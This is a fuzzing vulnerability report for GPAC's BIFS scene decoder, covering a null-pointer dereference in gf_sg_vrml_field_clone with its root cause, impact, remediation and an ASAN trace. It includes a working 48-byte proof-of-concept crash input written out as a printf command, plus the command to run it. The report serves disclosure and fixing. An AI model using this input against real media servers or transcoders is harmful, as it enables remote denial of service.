# gpac

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-476
**Upstream report**: [#3855](https://github.com/gpac/gpac/issues/3855)
**Evidence type**: ASAN

---


## Finding 1: Null-pointer dereference in GPAC BIFS scene decoder PROTO field clone leads to UBSAN SIGILL crash (remote DoS)

- **Severity**: high
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer (trapped via AddressSanitizer DEADLYSIGNAL)
- **Location**: `src/scenegraph/vrml_tools.c:1382 in gf_sg_vrml_field_clone (trap at +0x1e9b)`

**Root cause.** When the BIFS scene binary stream decodes a PROTO node, gf_sg_proto_create_node() clones each PROTO field's default value into the new instance, entering the complex multi-field (MF) branch of gf_sg_vrml_field_clone() (GF_SG_VRML_MFIMAGE / MFSTRING / MFURL / MFSCRIPT). The field type, the MF element count and the SFImage width/height/numComponents all come from attacker-controlled BIFS data. When an SFImage element's pixels pointer is NULL but size = width*height*numComponents is non-zero, memcpy(dest->pixels, orig->pixels, size) uses NULL as the source; when the MF count exceeds the limit (>5000000) gf_sg_vrml_mf_alloc() fails, dest is reset, yet the loop still iterates the original size so gf_sg_vrml_mf_get_item() returns dst_field == NULL. Both paths trip compiler-inserted UBSAN null/nonnull checks (ud1 trap instruction); executing the ud1 at 0x65f7e3 kills the process with SIGILL.

**Impact.** A remote attacker only needs to craft a media file embedding a malicious BIFS scene stream (MP4/TS/etc.); any GPAC process that parses/plays/transcodes it crashes deterministically (SIGILL; in a release build without sanitizers it is a NULL-dereference SIGSEGV). For always-on services such as media servers or transcode workers this is a remotely triggerable denial of service. Since a NULL dereference does not directly corrupt memory, the demonstrated impact is DoS; in the SFIMAGE branch an inconsistent size versus the source buffer may additionally cause an out-of-bounds read (information leak), but no direct RCE is evidenced.

**Remediation.** 1) In the GF_SG_VRML_SFIMAGE branch of gf_sg_vrml_field_clone(), verify orig->pixels is non-NULL and that size matches the source buffer before memcpy; 2) in the complex MFFields loop check the return values of gf_sg_vrml_mf_get_item()/gf_sg_vrml_mf_alloc() and bail out on failure instead of continuing with NULL pointers; 3) add multiplication-overflow and upper-bound checks for size = width*height*numComponents; 4) validate the MF element count of PROTO default values at decode time (cap at MAX_MFFIELD_ALLOC).

**Reproduction.**

- PoC file: `afl_crashes/id:000000,sig:04,src:001647,time:185277,execs:806472,op:havoc,rep:4 (also identical to seeds/seed_refine_000_crash_sigill.bin)`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
AddressSanitizer:DEADLYSIGNAL
=================================================================
==1052114==ERROR: AddressSanitizer: ILL on unknown address 0x555555bb37e3 (pc 0x555555bb37e3 bp 0x7fffffffd670 sp 0x7fffffffd600 T0)
    #0 0x555555bb37e3 in gf_sg_vrml_field_clone /src/workspace/src/scenegraph/vrml_tools.c
    #1 0x555555b87020 in gf_sg_proto_create_node /src/workspace/src/scenegraph/vrml_proto.c:824:5
    #2 0x555555d927d0 in gf_bifs_dec_node /src/workspace/src/bifs/field_decode.c:905:15
    #3 0x555555d6c3f3 in gf_bifs_dec_proto_list /src/workspace/src/bifs/com_dec.c:1191:12
    #4 0x555555d6e853 in BD_DecSceneReplace /src/workspace/src/bifs/com_dec.c:1413:6
    #5 0x555555d6f5cf in gf_bifs_dec_command /src/workspace/src/bifs/com_dec.c:1483:8
    #6 0x555555d5d293 in gf_bifs_decode_au /src/workspace/src/bifs/bifs_codec.c:292:7
    #7 0x55555592a999 in LLVMFuzzerTestOneInput /src/workspace/harness.c:72:13
    #8 0x555557eccd79 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #9 0x555557eccb79 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #10 0x555557ecc71b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #11 0x7ffff7904d8f  (/lib/x86_64-linux-gnu/libc.so.6+0x29d8f) (BuildId: 22ca0a83a4004122e30a69b597be96e134068616)
    #12 0x7ffff7904e3f in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x29e3f) (BuildId: 22ca0a83a4004122e30a69b597be96e134068616)
    #13 0x5555558445dd in _start (/work

==1052114==Register values:
rax = 0x0000000000012a77  rbx = 0x00007c2ff6be00b0  rcx = 0x00005555591adff0  rdx = 0x0000000000000001
rdi = 0x0000000000000001  rsi = 0x0000000000000001  rbp = 0x00007fffffffd670  rsp = 0x00007fffffffd600
 r8 = 0x0000000000000001   r9 = 0x0000000000000000  r10 = 0x5ab13fe500f92735  r11 = 0x0000000000000009
r12 = 0x0000
```

**Reproducer command.**

```bash
# standalone reproduction (any machine, not depending on this server):
#
# prerequisite: build the fuzz target. Recommended to run inside the oss-fuzz base-builder container (clang 22 + AFL++ 4.34a):
#   docker run --rm -v "$PWD":/src/workspace gcr.io/oss-fuzz-base/base-builder \
#       bash /src/workspace/oss-fuzz-build.sh
# the artifact is /out/gpac_bifs_laser_fuzzer (you can also reuse build/gpac_bifs_laser_fuzzer built in this report environment).
# this binary was instrumented by afl-clang-fast with CFLAGS="-fsanitize=address,undefined -fno-sanitize-recover=all".
#
# step 1: create the POC file poc.bin (crash input 1, 48 bytes, content embedded in this report trigger_paths[0].poc)
printf '\x00\x00\x00\x97\xff\x73\xf3\xf4\xf4\xf4\xf4\xf9\x62\x7f\xfb\xb9\xf9\xf9\xf9\xf9\x20\x00\x62\x62\xf9\xf9\x18\x7e\x64\x00\x7e\x7e\x7e\x7e\x7e\x7e\x7e\x7e\x7e\x7e\x7e\x7e\x7e\x00\x00\x19\xf0\xff' > poc.bin

# step 2: run (requires the OpenSSL 1.1 dynamic library; under ASAN disable GPAC's CSWTCH ODR false positive)
LD_LIBRARY_PATH=/tmp/ssl_libs \
ASAN_OPTIONS=detect_odr_violation=0:handle_sigill=1:abort_on_error=1 \
./gpac_bifs_laser_fuzzer poc.bin

# expected output: AddressSanitizer:DEADLYSIGNAL (SIGILL), process exit code 132.
# without setting handle_sigill=1 it likewise crashes with exit 132 (SIGILL).
# the crash stack is always located in gf_sg_vrml_field_clone (vrml_tools.c), call chain see terminal_output.
```

---
